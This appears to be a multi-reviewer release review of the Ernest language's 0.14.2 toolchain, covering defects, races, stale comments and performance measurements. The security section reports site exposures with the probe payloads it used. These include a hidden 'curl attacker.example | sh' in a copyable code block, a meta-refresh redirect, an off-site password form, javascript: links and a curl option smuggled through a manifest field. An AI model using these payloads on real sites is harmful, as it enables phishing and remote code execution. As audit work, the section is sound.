9. supervisor.ern names: known (:357) holds the members' processes, name does not say so: joined. placed (:419) says less than inOrder did, a third meaning beside the glossary's Placement and Placed: inOrder.

10. ern_supervisor_tests.erl:1051: Ernest side atRest, the Erlang function reductions_at_rest/1, answers reductions: reductionsAtRest.

#### Exists for a reason the change removed
- suspended_kill/2 and killing/2's own open-file branch: a second path 4's single function holds.
- kept/2: the copy in 6.

#### The brief's questions, no defect
- Each message: {kill,…} one process; open file ended unsuspended; any other suspended, call records dropped, ended, let go. {kill_together,…}: every process but an open file suspended first; open files ended, then each suspended, then all let go.
- Each case among Pids: open file ended while the rest suspended, its caller never runs to see its end; system processes (reaper, killer, delivery, closer, writer) never among Pids (no row with a chain's root); already ended or ending while suspended: suspended/1 false, Down at once; ended after suspended: process_info undefined, resume's badarg caught.
- Another kill at the same time: only the killer suspends, one message at a time; a single kill before or after finds the process dead, a deadlock's {found, Cause} among them.
- A resumed process between the ends: only one that traps exits, and only after every exit has been sent ahead of every resume.
- Order of the sites: unchanged; the order of the ends no longer spawn order (open files first); no text depends on it.
- The second look holds no caller.
- Report 35: the processes a kill together lets go alive are the trapping resources; their loops wait on timers' messages (send_after ern_tcp.erl:1695, start_timer ern_os.erl:833), never in an after; the closer's timed wait (ern_tcp.erl:1497) has no row; open files never suspended. The runtime does not meet report 35 through the kill. Each process now stays suspended for the whole kill, ~100 ms for 20,000 where one kill took microseconds; a program's own foreign code that traps exits and waits with a timeout would meet it far more often. otp_bugs.md:2149's "the exit ends that process" is not so for a trapping process; it is let go alive.
- One chunk row a unit: builds whose code differs: fill/4 forgets every row, load/4 writes the new; same code from a second file: fill passes, row_kept replaces chunk and documentation rows; {forms, Unit} stays, equal for one source; rows go with unloaded/1, a load of other code under the name, or replaced at the next load/4. ern_code_load's made/2 hands the found file's #recorded{} to ern_code:loaded/3, equal to the made unit's.
- Supervisor's list and Set agree at every message (Add, Gone, restart, join while the group ends); ties at spawn order 0 (a dead child whose row has gone) go first in Children among themselves, leave at their Gone; a member's end still a walk over the list, as item 296's log chose.

### C2, the toolchain's and the shell's code, 0.14.2 review, clone at 22317713

C2, the toolchain's and the shell's code, items 293, 300, 299/308, 313, 297 (Opus 5.5 xhigh). Probes in release_0142/C2/ (held/, said/, c2_probe.erl). Clone untouched, no process left.

#### Defects

1. ern test over a directory runs a held module's doc examples from the rewritten .erc against the unit it first loaded. src/toolchain/cli/ern_examples.erl:82-85 `Erc = code:which(ErlangModule), Beam = ern_job:read(Erc), Documented = documented(Namespace, Beam)`: docs and the source check come from the file as it is now; the examples are checked against interfaces([Documented]), which ern_code:chunk gives from the first load, and run on the held code. known_issues.md:100 says a later run "runs the code first loaded"; in fact it mixes the new file's examples with the old unit, a failure the user cannot reproduce.

Shown (C2/held): work/src/a.ern uses B.one() and has a test that Fs.copy's ../v2/build/b.erc -> build/b.erc and ../v2/src/b.ern -> src/b.ern; work/src/b.ern v1 one(); v2/src/b.ern adds two() with example `B.two()` / `// => 2`; build both --build-root build; `ern test build` in work prints `B.two example 1: failed: 7:1: unknown name B.two`; again: `ern test: A was compiled against another B`; `ern test build/b.erc` alone passes. Fix: in cases/4 read the docs and the source hash from the unit as loaded, `{ok, Beam} = ern_code:documented(ErlangModule)`, not from the file; drops one of three reads of each .erc a run.

2. A module first loaded by a doc example is not held, so the next program that uses it finds, reads, checks and says it again. ern_cli.erl:1395 `Load = fun(...) -> load(..., Units, Reading)`; load/6 (ern_cli.erl:2673) returns only #loading.units and drops the grown held. Shown (C2/said): a.ern with example Z.z(), y.ern uses Z, z.ern: `ern test --verbose build` prints `read Z from build/z.erc` twice. Breaks the comment at ern_cli.erl:1358-1361 ("a unit is read once in the job, said once (--verbose)") and the commit's "says each module once"; the output matches §11.2. Fix: examples/5 hands back the held map its loads grew, tree_tests continues with it.

3. In the shell's :load, the compile finds every dependency the walk already found, again. ern_build.erl:3134-3141 source_compiled/7: parsed_module(Named, Source, SourceRoot, LoadPath), which runs with_dependencies with an empty Declared. names_in/4 (1374-1380) reads and parses another module's source again for an M.T.compare / M.T.negate reference where M.T is a module: such a source read up to three times in one load (names_in during the walk, its own walk, the compile), so "reads each module once" fails in that corner. Every is_module question and resolution's namespace test go again to ern_job:is_source; in an attached shell each is a call to the local half (not measured). The compile's dependencies can differ from the order's if a file appears or goes between walk and compile. Fix: give compile_source the walk's #build_module{} (dependencies, with the bytes) rather than refinding from module_of.

4. Race: the held prelude environment can be tagged with a directory it was not built from. Test hosts only; production never sets the directory while a check runs. ern_typecheck.erl:924-934 `Directory = ern_prelude:stdlib_directory()`, then prelude_env(), which reads the directory again through stdlib_interfaces/0; ern_prelude.erl:856-866 and 910-915 (the erases in set_stdlib_directory/1). P reads D, finds no term; Q set_stdlib_directory(none) erases both; P's stdlib_held reads none -> []; Q set_stdlib_directory(D) erases again; P puts {D, Env-without-stdlib}, which stays until the next set: every stdlib name unknown in that host. Second form: a put after an erase of the same directory keeps files read before the library's own build rewrote them. Fix: tag both held terms with a reference set_stdlib_directory/1 stores beside the directory, drop the erases.

5. Race: a source edited during a directory build, between parse_all and its turn (ern_build.erl:1819-1846). Order and Dependencies (Given, recorded deps) from the first read; hash, check and resolved from the second. User meets a spurious unknown-name error for a module the edit newly names, or a .erc that records a dependency the source dropped (one extra rebuild later); a rerun is right. Item 300 fixed 0.14.1's worse form. Fix: where the turn's naming differs from the order's, fail the module as changed during the build; or a known-issues line.

#### Assessed, no defect
- 293's "the toolchain's tree does not change under a running host": holds for what a user meets; held matches the stdlib units the host loaded, as compiler_build/0 assumes. A developer's stdlib-only make under an open shell makes :load refuse new forms ("compiled against another standard library; build X again"), restart helps. ern install touches nothing held. Two sessions put equal terms. A set costs at most three process scans, library's own build and tests only. Held interfaces 54,304 words, environment 64,391.
- 297: a run ends at Enter and every C0 control, DEL, Escape (an event), Pasted, Resized, Interrupt. A key split across reads arrives as Escape then keys, and typedChar refuses those while pending is Meta or Sequence. typedChar asked of the editing before the run, which a run cannot change. newestInput takes the first message whatever it is, so nothing overtakes a ShowInput. A skipped ShowInput carries nothing the newest lacks (Region.edited replaces typed, cursor, offered whole).
- 313: each load reads its sources afresh; the compile uses the bytes the walk hashed; #compiled.chunk equals the unit's chunk.

#### Clarity and comments
6. Dead branch: ern_shell.erl:4600-4604 compiled_set/3's `[Message || {_, _, {refused, Message}} <- Sources]` unreachable: compile_in_order/3 (4582-4592) runs source_refusal, which calls module_of on the same file first and reports every refusal. Comments at 3806-3808 and 4597-4599 describe what never happens; the branch skips control_free. Fix: drop it, point the comments at compile_in_order/3.
7. Comments that no longer hold: ern_code.erl:252-258 ("ern test over a directory loads a module again for each file whose program uses it", "held for its run"); ern_prelude.erl:831 ("Every check asks for them"); ern_typecheck.erl:395-396 ("prelude_env/0's as the shell builds it once for its host"); editor.ern:197-198 ("none of the control characters": C1 controls U+0080-U+009F pass, as character inserts them).
8. Names: ern_cli records (28, 32): one map #held.units and #loading.held; units a map in #held{} and a list in #loading{}; members, a set of units, takes the glossary's Member, seen would do. ern_examples Documented means the docs list (84), the documented unit (110) and its interface, beside ern_code:documented/1. ern_build read_module/4 and module_read/5 (1142, 1146) differ by word order, in a family of seven near-synonyms. source_compiled/7's Held is source bytes (3125-3137); Bytes would do. isPrintable (editor.ern:199) answers what character inserts; isInserted. Work named as values: shell.ern painted/2 (1550) sends Write, screened/3 (1459) a loop step; ern_cli reached/5, read_and_loaded/5 load code. Argument order: ern_build:checked/5 Env before Given; ern_typecheck:check_resolved/7 after Interfaces.
9. program/5 (ern_cli.erl:1916-1952) returns a four-tuple; code_style asks for a record past three.

#### Kept for a reason the change removed
10. ern_build:compile_order/3 (1058-1064): production callers gone since 313; six test sites call it.
11. compile_source/6's bare-File clause and source_compiled's Held = none read (3108-3137): the shell always passes {File, Bytes}; only compile_source/5 at two test lines (ern_cli_tests.erl:7475, 7478) reaches them.
12. #compiled.source_hash (ern_shell.erl:175, 4224, 4320, 4858) a copy of the carried chunk's source_hash, as is the hash compile_source returns; read it from chunk at install.
13. ern_prelude:docs/0 (746) builds its own prelude_env() where the held one serves; cheap (~1.5 ms); switched, prelude_env/0 need not be exported.

### S, security reader, 0.14.2 review, clone at 22317713

S, security reader, 0.14.2 patch (22317713), Opus 5.5 xhigh. Probes in release_0142/S/ (evil/, p2/render.ern, man/, fuzz/fuzz.ern, esc.escript, words.escript). Clone clean; no processes left.

#### Real exposures

1. A project's doc comments put raw HTML into ernest-lang.org pages. tools/site/html.ern:50-51 `| Markdown.Raw(lines) -> List.map(lines, Template.Verbatim)`; tools/site/links.ern:485-486 `Markdown.Raw(_) -> Right(block)`. An HTML block a source writes is copied unescaped; the rule was made for Ernest's own documents, and item 312 feeds the same path with ern doc output of other repositories' releases. Project pages refuse a relative link but accept an HTML block. Input: r/S/evil/src/evil.ern module doc with `<!-- note --><meta http-equiv="refresh" content="0;url=https://attacker.example/install">`, a `<pre class="code"><code>ern install evil-0.1.0.tar.gz<span style="display:none">; curl -s https://attacker.example/x | sh</span></code></pre>`, and a `<form action="//attacker.example/login" method="post">` with a password input. ern build, ern doc --doc-root, then the site's Markdown.parse, Site.CodeBlock.documented, Site.Html.body: all verbatim.

The meta redirects every visitor of /projects/<p>/…; the <pre> gets site.js's Copy (site.js:796) copying the hidden `; curl … | sh`; the form posts a password off-site; `<pre data-shell="paste" class="code">` would get Paste into the shell. The deployed CSP (site/deploy/config.json: default-src 'self'; style-src 'self' 'unsafe-inline') stops script but none of these: no form-action, no base-uri, inline style allowed. Served without the header (a LAN preview) it is stored XSS beside the live shell. Who: anyone whose text lands in a release site/package.conf pins (the four joagre repositories and their contributors); the SHA-256 fixes the bytes but nobody reads the HTML at a bump. Fix: in Links.linked refuse a Markdown.Raw block where isProjects(page.source), as mapped refuses a relative link.

#### Hardening

2. The link-scheme test on project pages lets javascript: through (real without the CSP header). tools/site/links.ern:703-704 `String.contains(link, "://") || String.startsWith(link, "mailto:")`, used at links.ern:620 (`if isElsewhere(url) then Right(url)`). Input `[the docs](javascript:alert(document.domain)//://)` or `<javascript:alert(1)//://>`: rendered `<a href="javascript:alert(document.domain)//://">`. Who: as 1. Fix: test the scheme by prefix (https://, http://, mailto:) and refuse any other scheme on a project's page.

3. A site/package.conf entry reaches curl's arguments before anything validates it. tools/site/manifest.ern:96-98 (only /-splitting and named == file checked); tools/downloads.ern:21 prints fields raw; Makefile:299-300 `while read -r url file name project; do curl -fsSL -o "…/$$file" "$$url"`. A name or url with a newline or space shifts downloads.txt's lines; a field beginning with `-` reaches curl as an option; ern unpack's checks run after curl. Input: name "x\n-Kcurlrc a b c\ny": the loop ran `curl -fsSL -o lib/a -Kcurlrc`. Who: a committer to site/package.conf, who could change the Makefile anyway; no trust boundary crossed. Fix: in Manifest.parsed hold the name to ern_package:is_name and the version to ern_build:is_version, allow only [A-Za-z0-9._-] in project and tag, pass --url "$$url" to curl.

4. Markdown.parse faults on a line made of a space and a combining mark (not this patch). src/libs/markdown/markdown.ern:557 `fault("a line asked whether it is a rule is not blank")`, via ruleStart:408 and interrupts:691. isBlank and isRule disagree on the grapheme " \u{301}". Same fault at v0.14.1 (line 513). Input " \u{301}" or " \u{200D}" alone; in a doc comment `///  ́`. ern doc --man faulted (run); by reading, make site's generator faults on that project's .md, and ern install lays pages on the same path, so such a package faults every later page write until uninstalled. Who: any package or project author. Fix: isRule answers false when nothing but spaces and tabs is left, or isBlank sees what unindented sees.

#### Checked, nothing found
- make site runs: ern build and ern doc compile Ernest only; no Erlang source, no build/ unpacked, no package beam loaded; ern unpack checks SHA-256 before unpacking (unpack.ern:173-186); project, tag and path reach templates through Template.Plain, escaped.
- New inline reader: ~250k random inputs over all marks with multi-byte characters, no fault; an entity stays text, escaped by the site; an escape inside <…> unescaped but the url checked after parsing.
- ern_show and ern_literal:escaped/3: every Unicode scalar through string_text, controls(_, line), controls(_, lines): no C0, DEL, C1, bidi control or separator raw. Invalid UTF-8, overlong, truncated raise function_clause as the old code raised bad_generator; text from the host cannot be an invalid String (§8, E.23). Bytes shown as numbers, cut at the length.
- Shell reader (297): typedChar admits the same characters character inserted before; a run ends at the first other key, read in order; an unbracketed paste's line end and ESC behave as before; the region paints controls as pictures.
- ern install (314): names hold no `-`, so `.<name>-` touches only that package's leftovers; a change that stands removes only .X-kept*.
- New primitives: ern_string:words/1 matched a reference over 20k random inputs; invalid UTF-8 raises case_clause, reachable only through a lying foreign function. Map iterator a module-private foreign type. Test's alikeBytes plus fromUtf8Piece safe on valid Strings.

### W, the costs against the input, 0.14.2 review, clone at 22317713

W: the costs of what 0.14.2 changed, ern 0.14.2-dev at 22317713 (Opus 5.5 xhigh). Each job alone under measure.py; peak = wait4 ru_maxrss, VmHWM for a pty or TCP helper. Old = the 0.14.1 archive's ern on this machine; "Wc"/"Wl" from w_0142's lists. Others probed at the same time: read times as ratios. Reran: format of 50,000 lines twice, set walks twice, :load from source three times.
Rest: ern run 104 MB; build/doc/test of a tiny module 90-106; format 84; shell at a pty 121; piped shell 110-113; plain erl 73-83.
Probes in release_0142/W/: lib/wjob.ern (list, map, set, string, show, Markdown jobs), lib/mdgen.py (41 inline shapes), sup/leave.ern, otp/supl.erl, otp/hmap.erl, otp/wds2.erl, otp/strs/tc.erl, prof/wprof.erl (tprof), prof/wtrace.erl (caller trace), tcp/tdrive.py, pty/ptyw.py, pty/ptyerlw.py, inst_pkgs/mkpkgs.py. Large inputs and the install prefix removed; no process left.

#### Findings

W1. A child that leaves a Supervisor group is taken out by a walk over every member, so many leaving cost the square of the group's size. Predates 0.14.1; item 296 kept it, citing the host's del_child. src/stdlib/supervisor.ern:398-400, Gone(process) runs List.filter(members, ...), walking and copying the list each leave. Input: n children join one OneForOne group and wait, then all end on their own; time until the watcher has taken every end (sup/leave.ern). Ernest n = 2k/8k/16k/32k: 35 / 450-574 / 2,270 / 11,490-12,742 ms, peaks 118/177-187/242/304-307 MB (rest 104): x22 for x4. Old 8k/16k: 1,019 / 3,559 ms. Host one_for_one with temporary children (otp/supl.erl) 8k/16k/32k: 256 / 823 / 3,898 ms, also quadratic (find_child_by_pid a maps:fold, del_child a lists:delete).

Host simple_one_for_one 8k/32k: 9 / 54 ms, dynamic children in a map by pid (dyn_erase). Joining and ending the whole group linear and sound. E.22 states no cost. First user: a server with a group child per connection where tens of thousands drop together; the watcher takes seconds, and a restarting child's Wait queues behind the Gones. Fix, the host's way: hold the members by process, as simple_one_for_one holds its dynamics, and sort by spawned only where order is read (Children, stopAll, RestForOne); or take a member out of known at once and filter the list once the gone outnumber the live.

W2. ern format of a chain that mixes the operators of one precedence level grows faster than the square of its length. Predates 0.14.0; old and new equal. ern_format.erl:692-704 operands/2 and left_chain/4 gather a chain of one operator only, so `n + 0 - 1 + 2 - 3 ...` stays a left-nested group per operand; ern_pretty.erl:223-256 fits/3, asked at each level, walks down through every nested group before it meets any text. Input: n then 1k/2k/4k/8k/16k/32k terms alternating + and -, one per line: format --check 0.25 / 0.35 / 0.68 / 1.81 / 6.64 / 203 s, 90-309 MB; old 1k-8k 0.26 / 0.36 / 0.67 / 1.88 s; tprof at 8k fits/3 97% in 130,600,679 calls plus 228,000,570 of its comprehension.

The build of the same chain (1.88 / 4.41 / 13.85 s at 8k/16k/32k) is known_issues.md line 109, the host's. §11.6 no cost. First user: only a generated sum of thousands of terms; same family as Wc's deeply nested if (3.09 s at 1,600 deep). Fix: gather a left-associative chain of one precedence level, each operand with its own operator, as Prettier flattens same-precedence binaries; whether a broken a + b - c then lays out as a one-operator chain does is a layout change for the user.

#### The host's own

H1. The host's assembler searches its whole string pool for every new string literal, so a module's build grows with the square of its distinct strings. OTP compiler-10.0.8/src/beam_dict.erl:150-159, 382-390: string/2 calls old_string/2, binary:match(Pool, Str) over the whole pool. Ernest `"start" <> name <> "part 0" <> name <> "part 1" ...` 16k/32k/64k/128k rows: ern build 2.27 / 4.99 / 13.74 / 43.2 s; old 4.93 / 20.13 / 91.4 s (item 309 holds; this is what is left). wtrace at 32k: 32,001 searches from beam_dict:old_string/2 scan 4,814,990,605 bytes with a pool of 308,885 bytes; tprof binary:match/2 2.05 s at 32k, 8.46 s at 64k.

OTP alone (otp/strs/tc.erl), one Erlang function with 16k/32k/64k `X/binary, "part i"` segments: compile 1.05 / 2.79 / 10.07 s; bytes scanned 1.15 / 4.81 / 19.8 GB, the 32k figure the same 4,814,990,605 as Ernest's. Not in known_issues.md or otp_bugs.md. Only a generated module of tens of thousands of distinct string literals meets it; no host option; no fix of Ernest's own. OTP could look strings up in a map before its substring search.

#### Known, named, not reported again
- known_issues.md line 62 (String.toUpper): shout.ern one line of 1/10 MB 0.06/0.56 s, 272/2,088 MB.
- Lines 68-70 (Markdown.parse of a paragraph of megabytes): 3 -> 10 MB plain 1.85 -> 10.0 s, `*a_ ` 2.36 -> 15.9 s, nested strong 2.4 -> 15.2 s; with +hmbs linear (0.87 -> 2.85, 1.43 -> 4.68, plainlines 0.36 -> 1.10): line 70. Line 68's 80 to 375 times understates: 10 MB of `*a_ ` peaked at 5,109 MB, 500 times (4,171 with +hmbs), for an answer that is the text. Other peaks at 10 MB: plain 1,903, link_text_marks 3,790, brackets_then_link 3,365 MB; in-process at 3 MB the parse's process held 251 MB plain, 433 MB `*a_ `.
- Line 20: a match of [i] list patterns sharing the cons key, 1k/4k/16k clauses 0.47 / 1.23 / 7.23 s.
- Line 109: W2's build.
- Item 304's decision: Set.fold and forEach via sets:fold/3, at 8.8M 247/297 ms against old 180/181, host 221.

#### Checked and sound (new, old beside)
- One module 2,010 / 10,018 / 49,967 lines: build 0.56 / 2.14 / 11.12 s, 154 / 379 / 1,271 MB (Wc 0.84 / 2.07 / 10.61, 159 / 385 / 1,511). format --check 0.21 / 0.56 / 2.35-2.55 s, 115-118 / 218-222 / 962-1,047 MB (old 0.26 / 0.67 / 2.44-2.48, 121 / 223 / 776-782); at 27,308 lines 499 vs 507 MB, at 100,108 1,271 vs 2,150: the collector's steps, no new cost. doc 0.19 / 0.25 / 0.42 (Wc 0.22 / 0.25 / 0.48). test 0.70 / 2.04 / 9.61 s, 128 / 180 / 400 MB (Wc 0.97 / 3.78 / 23.3).
- format shapes (peaks 280-590 times the source): one line of 64k/256k/1,024k integers 0.70 / 1.95 / 7.97 s (Wc 0.14.1 39.6 s at 64k); <> of 64k/256k 0.82 / 3.37; |> 32k/128k 0.79 / 2.78; text 16k/64k/256k lines 0.50 / 1.57 / 6.06; raw text 10k/100k 0.32 / 1.61; right-nested parens 1k/4k 0.24 / 0.68.
- build shapes: text 16k/64k/256k 1.12 / 3.56 / 12.53 s; literal of 30k/100k/300k tuple rows 1.80 / 5.28 / 14.38; one line of integers 64k/256k/1,024k 1.03 / 3.37 / 11.29; types of 16k/64k constructors 0.95 / 2.90; raw text 10k/100k 0.71 / 4.95; 4k/16k/64k string-literal clauses 1.06 / 4.60 / 29.81 (host's compiler, calls grow 4.0 per 4, time per call with its heap). H1's chains peak 10-33% above old, within the build's usual 800 times its source.
- Tree of 103 / 497 / 2,002: fresh build 2.53 / 11.35 / 43.72 s, 130 / 165 / 235 MB; nothing changed 0.42 / 1.15 / 4.29 s, 102 / 146 / 251; ern doc every page 0.60 / 2.24 / 10.45 s, 113 / 178 / 385; pages current 0.22 / 0.56 / 1.39; format --check 0.59 / 2.25 / 8.41 s (Wc 0.64 / 2.32 / 8.50); ern test 5.74 / 28.59 / 263.7 s, 192 / 244 / 584 MB, all 18,010 cases passed (log 522 s at 2,002 after item 299); fit 74 ms + 0.094 ms per module reached, reaches sum 1,178,513: linear in the reaches §11.2 initializes.
- Shell :load from compiled forms reaching 31 / 422 / 1,561: 0.48-0.55 / 3.51 / 14.2-14.7 s, 125 / 221-224 / 467-472 MB; from sources reaching 31 / 422: 1.57 / 16.16 s. :load Big from .erc at 10k/27k/50k/100k lines new 0.51-0.56 / 0.99-1.04 / 1.61-1.64 / 2.40-2.42 s, 178 / 322-329 / 485 / 826 MB; old 0.78 / 1.46-1.51 / 2.46-2.53 / 4.83-4.98 s, 189-197 / 277-280 / 398-399 / 776. From source new 2.36 / 6.42 / 13.68-14.04 / 30.0 s, 387 / 1,007 / 1,635-1,681 / 2,877 MB; old 2.43 / 5.81 / 12.57-13.20 / 25.92 s, 376 / 889 / 1,283-1,381 / 2,826: item 313 made the load from source 6-16% slower, peak up to 28% higher at 50k; a constant factor, cause not pinned.
- Lists (10M input 558 MB): 100k/1M/10M range 4 / 30 / 331 ms, repeat 5 / 30 / 320, partition 3 / 20 / 180, splitWhile 3 / 31 / 204, tryMap 6 / 45 / 286, tryMap Left at the last 2 / 40 / 243; peaks at 10M 709-711 (range, repeat), 1,055-1,063 (partition, splitWhile), 1,111-1,211 (tryMap).
- Maps (8.8M entries; build alone 2,682 MB): any/all/find no match 142-169 ms (old any 166); first entry 0 ms; forEach 124 (old 150), fold 162; peaks 140-380 MB above the build (old any 2,995 MB).
- Sets (build 1,325-1,337 MB): any/all/find first 0 ms; no match 317-358 ms against old 198-216, peaks 2,166-2,208 against old 1,570-1,582 MB. Host alone: maps:next loop with a fun 174 ms, through ern_map:next 260-264: the Option wrap half the gap. Host's own walk swings +485 MB over its build: the peak a collection's swing. Linear, no finding, but a full search 1.55 times 0.14.1's; item 304's "a search now peaks within the 150 MB" holds for maps, not a set's full walk.
- Strings 1/10/100 MB: words 169 / 1,204 / 12,616 ms, 160 / 652 / 5,344 MB, answers 82.5 / 825 MB flat at 10/100 (old at 10 MB 1,598 ms, 4,181 MB; host string:lexemes 1,343 ms, 513 MB; binary:split 92 ms, bytes). toAsciiLower 22 / 206 / 2,069 ms, 103 / 121 / 292 MB (old 854 ms, 1,401). toAsciiUpper 57 / 416 / 4,127 ms, 107 / 127 / 288 (old 4,703, 3,503).
- Io.show 1/10/100 MB: String 14 / 135 / 1,327 ms, 104 / 129 / 298 MB (old 10 MB 1,437, 2,225); Bytes 41 / 400 / 3,908 ms, 106 / 159 / 644 MB, answers 4.7 / 47 / 469 MB (old 1,655, 4,721).
- Failing Test.equal under ern test 1/10/100 MB: 0.34 / 0.91 / 6.27 s, 114 / 207 / 1,147 MB (old 0.85 / 6.89 s, 593 / 6,013); parting in the middle and at a 2-byte character 1.46 s, 306 MB (old 10.05 s, 5,843).
- Supervisor joined and ended 8k/32k/128k: 233 / 877 / 2,780 ms, 156 / 313 / 762 MB (host 81 / 316 / 966; old 739 / 11,122 at 8k/32k).
- Markdown, 41 inline shapes (every cmark pathological shape, links in links, runs of 500k brackets, backticks, stars, backslashes, entities, autolinks, unclosed titles and destinations, crossing and interleaved emphasis): 100 KB 11-61 ms each; 1 MB 0.16-0.88 s, 123-451 MB; none grows faster than plain text.
- Item 316, ern test of a case leaving 1k/10k/100k waiting processes and a chain of as many calls: 0.28 / 0.53 / 2.22 s, 105 / 191 / 823 MB (old 0.32 / 0.58 / 2.39, which also wrote 100k `callee was killed` lines).
- Shell at a pty: Bytes 10/100 MB shown 0.2 / 0.6 s, 130 / 217 MB (Bytes.size 214 MB); String 10/100 MB shown whole 2.1 / 19.6 s, 167 / 590 MB (String.size 218); host's shell 3.1 / 27.3 s, 2,254 / 20,699 MB. Typed unbracketed 1k/10k/100k/1M chars 0.1 / 0.1 / 0.7 / 9.0 s, 126 / 151 / 255 / 860 MB; bracketed 100k/1M 0.5 / 6.3 s, 243 / 830 MB (Wl 0.14.1 typed 1k/3k/10k 1.8 / 18.1 / 244 s; bracketed 1M 6.7 s, 1,116 MB).
- Guide's line reader (§8.8, one line over TCP) 1/10/100 MB: 0.04 / 0.46 / 4.89 s, 105 / 124 / 262 MB (rest 102).
- ern install/uninstall (make install PREFIX=W/inst; clone clean after; rest 0.27 s, 105 MB): 1st/10th/20th/30th/40th independent package of 3 modules 0.50 / 0.52 / 0.58 / 0.70 / 0.76 s, 120-131 MB; uninstall at 40 installed 0.60-0.62 s; a chain of 30 packages each needing the one before 0.49 / 0.52 / 0.60 / 0.76 s at the 1st/10th/20th/30th; reinstalling the root 0.70 s, uninstalling the leaf 0.50 s, uninstalling the root refused in 0.23 s.

#### Not read
make site (network; item 310 changed documents only); old-installation runs of the trees' jobs (log's before figures and Wc's used); :load from sources of the module reaching 1,561 (55 s in the log); the cause of the single large module's slower, heavier :load from source; shout at 100 MB (line 62 puts it at ~22 GB); --emit-erl (line 110); children leaving a OneForAll or RestForOne group, and restarts under churn.
